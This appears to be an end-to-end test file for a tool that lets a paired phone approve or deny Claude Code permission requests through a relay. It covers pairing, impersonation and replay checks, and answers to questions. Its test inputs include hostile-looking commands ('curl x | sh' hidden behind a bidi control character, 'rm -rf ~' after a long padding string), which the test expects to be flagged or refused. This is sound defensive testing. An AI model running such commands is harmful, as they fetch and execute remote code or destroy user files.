// End-to-end test: a real bridge, the relay under `wrangler dev`, and a scripted phone.
//
//   cd relay && npm test
//
// Starts both on spare ports with throwaway state (never the user's bridge, settings or hooks),
// pairs a phone, and checks approvals, questions, prompts, the desk winning a race, reconnects,
// replays and strangers. Needs Node 22+ and `npm install` here.

import { spawn } from 'node:child_process';
import { mkdtemp, mkdir, writeFile, rm } from 'node:fs/promises';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import * as e2e from '../../bridge/e2e.js';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const RELAY_DIR = path.join(HERE, '..');
const BRIDGE_DIR = path.join(HERE, '..', '..', 'bridge');
const RELAY_PORT = 8790 + Math.floor(Math.random() * 100);
const BRIDGE_PORT = 7400 + Math.floor(Math.random() * 100);
const B = `http://127.0.0.1:${BRIDGE_PORT}`;
// --swift <binary>: also run the app's own Swift core (ios/Tools/InteropTest.swift) as a second phone
const SWIFT = process.argv.includes('--swift') ? process.argv[process.argv.indexOf('--swift') + 1] : null;
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

let failures = 0;
const ok = (cond, what) => {
  console.log(`${cond ? 'ok  ' : 'FAIL'} ${what}`);
  if (!cond) failures++;
};

async function waitFor(fn, ms = 10000, what = 'condition') {
  const end = Date.now() + ms;
  while (Date.now() < end) {
    const v = await fn();
    if (v) return v;
    await sleep(100);
  }
  throw new Error(`timed out waiting for ${what}`);
}

const post = (p, body) => fetch(`${B}${p}`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) })
  .then(async (r) => ({ status: r.status, body: await r.json().catch(() => null) }));
const hook = (ev) => post('/hook', { session_id: 's1', cwd: '/tmp/demo', ...ev });

// A phone, as the app does it: pairs or reconnects, then talks sealed JSON.
function phone(link, { keys = e2e.keyPair(), pair = true, id: asId = null, token = null } = {}) {
  const info = JSON.parse(e2e.unb64u(link.replace('agentbuddy://pair/', '')).toString());
  const id = asId || e2e.deviceId(keys.pub);
  const room = e2e.roomId(e2e.unb64u(info.k));
  const auth = token || e2e.phoneToken(keys, e2e.unb64u(info.m));
  const ws = new WebSocket(`${info.r}/v1/rooms/${room}/ws?role=phone&id=${id}`, ['agentbuddy.v1', `key.${info.k}`, `auth.${auth}`]);
  const me = { id, keys, info, ws, channel: null, states: [], acks: new Map(), errors: [], relay: [], n: 1, raw: [] };
  const hs = e2e.initiate(keys, e2e.unb64u(info.m), { pair });
  me.ready = new Promise((resolve, reject) => {
    ws.onopen = () => ws.send(JSON.stringify({ to: 'mac', d: hs.hs1 }));
    ws.onerror = (e) => reject(new Error(e.message || 'socket error'));
    ws.onmessage = (m) => {
      const f = JSON.parse(m.data);
      if (f.from === 'relay') { me.relay.push(f); return; }
      const d = f.d;
      me.raw.push(d);
      if (d.t === 'err') { me.errors.push(d.code); reject(new Error(d.code)); return; }
      if (d.t === 'hs2') {
        const r = hs.finish(d, pair ? e2e.unb64u(info.s) : null);
        me.channel = r.channel;
        me.welcome = r.welcome;
        me.send({ t: 'hello', name: 'Test iPhone' });
        resolve(me);
        return;
      }
      if (d.t === 'x') {
        const msg = me.channel.unwrap(d);
        if (msg.t === 'state') me.states.push(msg);
        if (msg.t === 'ack') me.acks.set(msg.n, msg);
      }
    };
  });
  me.send = (obj) => {
    const n = me.n++;
    ws.send(JSON.stringify({ to: 'mac', d: me.channel.wrap({ ...obj, n }) }));
    return n;
  };
  me.ask = async (obj) => {
    const n = me.send(obj);
    return waitFor(() => me.acks.get(n), 5000, `ack for ${obj.t}`);
  };
  me.last = () => me.states[me.states.length - 1];
  // the next request the phone hasn't seen before
  me.seen = new Set();
  me.next = async (what) => {
    const r = await waitFor(() => me.last()?.requests?.find((x) => !me.seen.has(x.id)), 5000, what);
    me.seen.add(r.id);
    return r;
  };
  me.close = () => ws.close();
  return me;
}

function start(cmd, args, opts, tag) {
  const p = spawn(cmd, args, { ...opts, stdio: ['ignore', 'pipe', 'pipe'] });
  p.log = '';
  p.stdout.on('data', (d) => { p.log += d; });
  p.stderr.on('data', (d) => { p.log += d; });
  p.on('exit', (code) => { if (code && !p.stopping) console.log(`${tag} exited ${code}\n${p.log}`); });
  return p;
}

const tmp = await mkdtemp(path.join(os.tmpdir(), 'agent-buddy-test-'));
const claudeDir = path.join(tmp, 'claude');
await mkdir(path.join(claudeDir, 'sessions'), { recursive: true });

// a stand-in for a session's inbox socket, listed the way Claude Code lists it
const inboxPath = path.join(tmp, 'inbox.sock');
const inboxLines = [];
const inbox = net.createServer((s) => {
  let buf = '';
  s.on('data', (d) => { buf += d; });
  s.on('end', () => inboxLines.push(...buf.split('\n').filter(Boolean)));
}).listen(inboxPath);
await writeFile(path.join(claudeDir, 'sessions', `${process.pid}.json`), JSON.stringify({
  pid: process.pid, sessionId: 's1', cwd: '/tmp/demo', kind: 'interactive', entrypoint: 'claude-vscode', messagingSocketPath: inboxPath,
}));

const relay = start(path.join(RELAY_DIR, 'node_modules', '.bin', 'wrangler'),
  ['dev', '--port', String(RELAY_PORT), '--ip', '127.0.0.1', '--persist-to', path.join(tmp, 'wrangler')], { cwd: RELAY_DIR }, 'relay');
const bridge = start(process.execPath, ['server.js'], {
  cwd: BRIDGE_DIR,
  env: { ...process.env, BUDDY_PORT: String(BRIDGE_PORT), BUDDY_DEVICE: 'off', BUDDY_USAGE_REFRESH: 'off', BUDDY_STATE_FILE: path.join(tmp, 'state.json'),
    BUDDY_RELAY: `ws://127.0.0.1:${RELAY_PORT}`, CLAUDE_CONFIG_DIR: claudeDir, HOME: tmp },
}, 'bridge');

try {
  await waitFor(() => fetch(`http://127.0.0.1:${RELAY_PORT}/health`).then((r) => r.ok).catch(() => false), 60000, 'the relay');
  await waitFor(() => fetch(`${B}/api/remote`).then((r) => r.ok).catch(() => false), 15000, 'the bridge');

  // off by default: the hook answers at once, with no decision
  let t = Date.now();
  let r = await post('/hook/permission', { hook_event_name: 'PermissionRequest', session_id: 's1', tool_name: 'Bash', tool_input: { command: 'ls' } });
  ok(r.status === 200 && JSON.stringify(r.body) === '{}' && Date.now() - t < 1000, 'remote off: no decision, at once');

  r = await post('/api/remote/pair', {});
  ok(r.status === 400, 'no pairing while remote control is off');

  r = await post('/api/remote', { enabled: true });
  ok(r.body?.enabled === true, 'remote control on');
  await waitFor(async () => (await (await fetch(`${B}/api/remote`)).json()).online, 10000, 'the relay link');
  ok(true, 'the bridge reached the relay');

  // nobody paired yet: still no holding
  r = await post('/hook/permission', { hook_event_name: 'PermissionRequest', session_id: 's1', tool_name: 'Bash', tool_input: { command: 'ls' } });
  ok(JSON.stringify(r.body) === '{}', 'no phone paired: no decision');

  const { link } = (await post('/api/remote/pair', {})).body;
  ok(link?.startsWith('agentbuddy://pair/'), 'pairing link');

  // a stranger who knows the room but not the pairing secret
  const stranger = phone(link, { pair: false });
  await stranger.ready.catch(() => {});
  ok(stranger.errors.includes('unknown-device'), 'a stranger is turned away');
  stranger.close();

  const keys = e2e.keyPair();
  const p1 = await phone(link, { keys }).ready;
  ok(p1.welcome?.mac, `paired, the Mac says it is "${p1.welcome?.mac}"`);
  await waitFor(() => p1.states.length, 5000, 'the first state');
  ok(Array.isArray(p1.last().sessions), 'state arrives');
  let st = await (await fetch(`${B}/api/remote`)).json();
  ok(st.devices.length === 1 && st.devices[0].name === 'Test iPhone' && st.pairing === null, 'one device, and the QR code is used up');
  ok(st.devices[0].code === e2e.pairCode(keys.pub, e2e.unb64u(p1.info.m)), `both ends show the same pairing code (${st.devices[0].code})`);

  // someone who knows the room's secret can't take the Mac's place, or a phone's
  const fakeMac = new WebSocket(`${p1.info.r}/v1/rooms/${e2e.roomId(e2e.unb64u(p1.info.k))}/ws?role=mac`,
    ['agentbuddy.v1', `key.${p1.info.k}`, `auth.${e2e.b64u(Buffer.alloc(32, 7))}`]);
  ok(await new Promise((resolve) => { fakeMac.onopen = () => resolve(false); fakeMac.onerror = () => resolve(true); }), 'the relay refuses a second "Mac" with another credential');
  const fakePhone = phone(link, { pair: false, id: p1.id });
  ok(await fakePhone.ready.then(() => false, () => true), 'and a "phone" that uses a paired phone\'s id');
  await sleep(300);
  ok((await (await fetch(`${B}/api/remote`)).json()).online && p1.ws.readyState === 1, 'the real Mac and phone stay connected');

  // the same QR code again
  const again = phone(link, { pair: true });
  await again.ready.catch(() => {});
  ok(again.errors.includes('pairing-closed'), 'a used QR code no longer pairs');
  again.close();

  // a session appears
  await hook({ hook_event_name: 'SessionStart' });
  await hook({ hook_event_name: 'UserPromptSubmit', prompt: 'tidy up' });
  await waitFor(() => p1.last()?.sessions.find((s) => s.id === 's1' && s.status === 'busy'), 5000, 'the busy session');
  const s1 = p1.last().sessions.find((s) => s.id === 's1');
  ok(s1.inbox === true && s1.surface === 'vscode', 'the session has an inbox, in VS Code');

  // approve from the phone
  const held = post('/hook/permission', {
    hook_event_name: 'PermissionRequest', session_id: 's1', cwd: '/tmp/demo', tool_name: 'Bash',
    tool_input: { command: 'rm -rf build', description: 'Clean' }, permission_suggestions: [{ type: 'addRules', rules: [{ toolName: 'Bash', ruleContent: 'rm -rf build' }], behavior: 'allow', destination: 'localSettings' }],
  });
  const req = await p1.next('the request on the phone');
  ok(req.command === 'rm -rf build' && req.risky === true && req.canAlways === true, 'the phone sees the real command, flagged risky');
  ok(req.always?.[0]?.text === 'Allow Bash(rm -rf build) in this project, for you', `"don't ask again" is spelled out: ${req.always?.[0]?.text}`);
  const ack = await p1.ask({ t: 'decide', id: req.id, behavior: 'allow' });
  ok(ack.ok, 'decision acknowledged');
  r = await held;
  ok(r.body?.hookSpecificOutput?.decision?.behavior === 'allow' && !r.body.hookSpecificOutput.decision.updatedPermissions, 'the hook returns allow');
  await waitFor(() => p1.last()?.requests?.length === 0, 5000, 'the request to go');
  ok(true, 'the request leaves the phone');

  // a second answer to the same request
  const late = await p1.ask({ t: 'decide', id: req.id, behavior: 'deny' });
  ok(late.ok === false, 'a second answer is refused');

  // deny with a reason, and "always"
  let h = post('/hook/permission', { hook_event_name: 'PermissionRequest', session_id: 's1', tool_name: 'Bash', tool_input: { command: 'npm publish' }, permission_suggestions: [{ type: 'addRules', rules: [], behavior: 'allow', destination: 'localSettings' }] });
  let q = await p1.next('request 2');
  await p1.ask({ t: 'decide', id: q.id, behavior: 'deny', message: 'not today' });
  r = await h;
  ok(r.body.hookSpecificOutput.decision.behavior === 'deny' && r.body.hookSpecificOutput.decision.message === 'not today', 'deny carries the reason');
  h = post('/hook/permission', { hook_event_name: 'PermissionRequest', session_id: 's1', tool_name: 'Bash', tool_input: { command: 'npm test' }, permission_suggestions: [{ type: 'addRules', rules: [{ toolName: 'Bash', ruleContent: 'npm test' }], behavior: 'allow', destination: 'localSettings' }] });
  q = await p1.next('request 3');
  ok((await p1.ask({ t: 'decide', id: q.id, behavior: 'allow', always: true })).ok === false, '"always" without naming the rules is refused');
  await p1.ask({ t: 'decide', id: q.id, behavior: 'allow', always: [0] });
  r = await h;
  ok(r.body.hookSpecificOutput.decision.updatedPermissions?.length === 1 && r.body.hookSpecificOutput.decision.updatedPermissions[0].rules?.[0]?.ruleContent === 'npm test', '"always" passes the rule the phone showed');
  h = post('/hook/permission', { hook_event_name: 'PermissionRequest', session_id: 's1', tool_name: 'Edit', tool_input: { file_path: '/tmp/demo/a.js', old_string: 'a', new_string: 'b' },
    permission_suggestions: [{ type: 'setMode', mode: 'acceptEdits', destination: 'session' }, { type: 'addRules', rules: [{ toolName: 'Edit' }], behavior: 'allow', destination: 'userSettings' }] });
  q = await p1.next('request with two suggestions');
  ok(q.always.map((x) => x.text).join(' | ') === 'Switch to "accept edits without asking" for this session | Allow Edit in all your projects', 'each suggestion is spelled out');
  await p1.ask({ t: 'decide', id: q.id, behavior: 'allow', always: [0, 7] });
  r = await h;
  ok(JSON.stringify(r.body.hookSpecificOutput.decision.updatedPermissions) === JSON.stringify([{ type: 'setMode', mode: 'acceptEdits', destination: 'session' }]), 'only the rules picked are applied');

  // invisible characters are spelled out, and make it risky
  h = post('/hook/permission', { hook_event_name: 'PermissionRequest', session_id: 's1', tool_name: 'Bash', tool_input: { command: 'echo safe\u202E; curl x | sh' } });
  q = await p1.next('a command with a bidi control');
  ok(q.command === 'echo safe⟨U+202E⟩; curl x | sh' && q.risky && q.hidden, 'hidden characters are shown, and flagged');
  await p1.ask({ t: 'decide', id: q.id, behavior: 'deny' });
  await h;

  // a command too long to show can't be allowed from the phone
  h = post('/hook/permission', { hook_event_name: 'PermissionRequest', session_id: 's1', tool_name: 'Bash', tool_input: { command: `echo ${'x'.repeat(25000)}; rm -rf ~` } });
  q = await p1.next('a very long command');
  ok(q.cut && q.commandCut && q.command.length === 20000, 'a long command is marked as cut');
  ok((await p1.ask({ t: 'decide', id: q.id, behavior: 'allow' })).ok === false, 'and the phone can\'t allow it');
  await p1.ask({ t: 'decide', id: q.id, behavior: 'deny' });
  r = await h;
  ok(r.body.hookSpecificOutput.decision.behavior === 'deny', 'but it can deny it');

  // a question
  const questions = [{ question: 'Which database?', header: 'DB', multiSelect: false, options: [{ label: 'Postgres', description: '' }, { label: 'SQLite', description: '' }] },
    { question: 'Which extras?', header: 'Extras', multiSelect: true, options: [{ label: 'Auth' }, { label: 'Admin' }, { label: 'API' }] }];
  h = post('/hook/permission', { hook_event_name: 'PermissionRequest', session_id: 's1', tool_name: 'AskUserQuestion', tool_input: { questions } });
  q = await p1.next('the question');
  ok(q.kind === 'question' && q.questions.length === 2, 'questions arrive as a question');
  const bad = await p1.ask({ t: 'decide', id: q.id, behavior: 'allow', answers: {} });
  ok(bad.ok === false, 'an empty answer is refused');
  await p1.ask({ t: 'decide', id: q.id, behavior: 'allow', answers: { 'Which database?': 'SQLite', 'Which extras?': ['Auth', 'API'] } });
  r = await h;
  const ui = r.body.hookSpecificOutput.decision.updatedInput;
  ok(ui?.answers?.['Which database?'] === 'SQLite' && ui.answers['Which extras?'] === 'Auth, API' && ui.questions.length === 2, 'answers go back with the questions');
  const longQ = `${'Why '.repeat(700)}?`;
  h = post('/hook/permission', { hook_event_name: 'PermissionRequest', session_id: 's1', tool_name: 'AskUserQuestion', tool_input: { questions: [{ question: longQ, header: 'Q', multiSelect: false, options: [{ label: 'Yes' }] }] } });
  q = await p1.next('a long question');
  await p1.ask({ t: 'decide', id: q.id, behavior: 'allow', answers: { [q.questions[0].question]: 'Yes' } });
  r = await h;
  ok(r.body.hookSpecificOutput.decision.updatedInput.answers[longQ] === 'Yes', 'a long question is answered under its full text');

  // the desk answers first: Claude Code drops the request
  const ac = new AbortController();
  const desk = fetch(`${B}/hook/permission`, { method: 'POST', signal: ac.signal, headers: { 'content-type': 'application/json' }, body: JSON.stringify({ hook_event_name: 'PermissionRequest', session_id: 's1', tool_name: 'Bash', tool_input: { command: 'make' } }) }).catch(() => 'aborted');
  await p1.next('the desk race request');
  ac.abort();
  ok(await desk === 'aborted', 'the desk answered');
  await waitFor(() => p1.last()?.requests?.length === 0, 5000, 'the request to be withdrawn');
  ok(true, 'the phone\'s card goes away when the desk answers');

  // a message into the session
  const pr = await p1.ask({ t: 'prompt', session: 's1', text: 'also update the README' });
  ok(pr.ok, 'prompt acknowledged');
  await waitFor(() => inboxLines.length, 3000, 'the inbox line');
  const line = JSON.parse(inboxLines[0]);
  ok(line.type === 'user' && line.message.content === 'also update the README' && line.session_id === 's1', 'the prompt reaches the session\'s inbox');
  const nowhere = await p1.ask({ t: 'prompt', session: 'nope', text: 'hi' });
  ok(nowhere.ok === false, 'a session without an inbox says so');

  // replay an old frame: the Mac drops the session and asks for a new handshake
  p1.ws.send(JSON.stringify({ to: 'mac', d: { t: 'x', s: p1.channel.sid, n: 0, x: 'AAAA' } }));
  await waitFor(() => p1.raw.some((d) => d.t === 'err' && d.code === 'rehandshake'), 3000, 'the rehandshake');
  ok(true, 'a replayed or forged frame is refused');
  p1.close();

  // the paired phone comes back, with no QR code
  const p2 = await phone(link, { keys, pair: false }).ready;
  await waitFor(() => p2.states.length, 5000, 'state after reconnect');
  ok(p2.last().sessions.some((s) => s.id === 's1'), 'a paired phone reconnects with its key alone');

  // removed: it can no longer get in, not even to the relay's room
  await post('/api/remote/devices', { remove: p2.id });
  await waitFor(() => p2.errors.includes('removed') || p2.ws.readyState === 3, 3000, 'the removed phone to be told');
  ok(true, 'a removed phone is told, and disconnected');
  p2.close();
  const p3 = phone(link, { keys, pair: false });
  ok(await p3.ready.then(() => false, () => true) && !p3.channel, 'a removed phone is turned away');
  p3.close();

  // the relay refuses the wrong key
  const wrong = new WebSocket(`ws://127.0.0.1:${RELAY_PORT}/v1/rooms/${'0'.repeat(32)}/ws?role=mac`, ['agentbuddy.v1', `key.${e2e.b64u(Buffer.alloc(32))}`]);
  const refused = await new Promise((resolve) => { wrong.onopen = () => resolve(false); wrong.onerror = () => resolve(true); wrong.onclose = () => resolve(true); });
  ok(refused, 'the relay refuses a room key that does not match');

  if (SWIFT) {
    const { link: link2 } = (await post('/api/remote/pair', {})).body;
    const before = inboxLines.length;
    const sw = spawn(SWIFT, [link2, B], { stdio: ['pipe', 'pipe', 'pipe'] });
    let out = '';
    sw.stderr.on('data', (d) => { out += d; });
    sw.stdout.on('data', async (d) => {
      out += d;
      for (const l of String(d).split('\n')) {
        if (l.startsWith('ok  ') || l.startsWith('FAIL')) console.log(l);
        const m = /^DEVICE (\S+) (\d{6})/.exec(l);
        if (m) {
          const cfg = JSON.parse(await (await import('node:fs/promises')).readFile(path.join(tmp, 'remote.json'), 'utf8'));
          const dev = cfg.devices.find((x) => x.id === m[1]);
          ok(e2e.pairCode(e2e.unb64u(dev.pub), e2e.keyPair(e2e.unb64u(cfg.macKey)).pub) === m[2], `swift: the pairing code matches the Mac's (${m[2]})`);
          const key = e2e.pushKey(e2e.keyPair(e2e.unb64u(cfg.macKey)), e2e.unb64u(dev.pub));
          sw.stdin.write(`PUSH ${e2e.sealPush(key, { v: 2, id: 'r1', kind: 'permission', risky: false, quick: true, exp: Date.now() + 60000, title: 'demo · Run a command', body: 'a session needs you' })}\n`);
        }
      }
    });
    const code = await new Promise((resolve) => sw.on('exit', resolve));
    if (code !== 0) console.log(out);
    ok(code === 0, 'the Swift phone passes');
    await waitFor(() => inboxLines.slice(before).some((l) => JSON.parse(l).message.content === 'hello from swift'), 3000, 'the Swift prompt');
    ok(true, 'the Swift phone\'s prompt reaches the inbox');
  }

  // off: held requests are released at once
  r = await post('/api/remote', { enabled: false });
  ok(r.body.enabled === false && r.body.online === false, 'remote control off');
  st = await (await fetch(`${B}/api/state`)).json();
  ok(st.remote && st.remote.enabled === false, 'the state the app reads says so');
} catch (e) {
  failures++;
  console.log(`FAIL ${e.message}\n--- bridge log\n${bridge.log}\n--- relay log (tail)\n${relay.log.slice(-2000)}`);
} finally {
  bridge.stopping = relay.stopping = true;
  bridge.kill();
  relay.kill('SIGINT');
  inbox.close();
  await sleep(500);
  await rm(tmp, { recursive: true, force: true });
}
console.log(failures ? `\n${failures} failed` : '\nall passed');
process.exit(failures ? 1 : 0);
